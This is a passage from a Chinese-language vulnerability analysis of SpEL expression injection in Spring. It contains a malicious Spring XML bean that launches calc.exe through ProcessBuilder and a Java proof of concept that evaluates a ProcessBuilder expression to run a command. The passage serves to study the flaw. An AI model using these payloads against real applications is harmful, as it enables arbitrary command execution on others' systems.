继续跟进，try 块中熟悉的 SpEL 表达式注入的味道，既然对 Expression 对象进行了获取，并且也对 SpEL 表达式进行了解析，那它必不可少绝对会有 getValue 去触发，果然在 try 块的最后进行了 getValue 操作

![image.png](./images/66.webp)

SpEL 中基本的使用必须要有 SpEL 表达式的解析器，Expression 实体（用来存放解析器解析后的结果），如果有参数设置的需要，要用到 SpEL 的上下文`ParserContext`，这里我们肯定是需要的
重回我们写的 SpringXML 文件

```xml
<beans xmlns="http://www.springframework.org/schema/beans"
       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
       xsi:schemaLocation="
     http://www.springframework.org/schema/beans http://www.springframework.org/schema/beans/spring-beans.xsd">
    <bean id="cn" class="java.lang.ProcessBuilder">
        <constructor-arg value="calc.exe" />
        <property name="what" value="#{ cn.start() }"/>
    </bean>
</beans>
```

首先 PreocessBuilder 的有参构造是必须要有的，但是第二个标签属性为什么需要呢？而且参数在`ProcessBuilder`并不需要，这里涉及 SpEL 表达式执行的流程（具体流程日后分析，个人猜测是 SpEL 表达式内容是单独获取到之后再单独执行）
类似于下面的 POC 同样的效果

```java
import org.springframework.expression.EvaluationContext;
import org.springframework.expression.Expression;
import org.springframework.expression.ExpressionParser;
import org.springframework.expression.spel.standard.SpelExpressionParser;
import org.springframework.expression.spel.support.StandardEvaluationContext;

public class ExpressionTest {
    public static void main(String[] args) {
        ExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression("new java.lang.ProcessBuilder(new String[]{\"calc\"}).start()");
        //EvaluationContext context = new StandardEvaluationContext();
        //context.setVariable("end", "~");
        System.out.println(expression.getValue());
        //System.out.println(expression.getValue(context));
    }
```
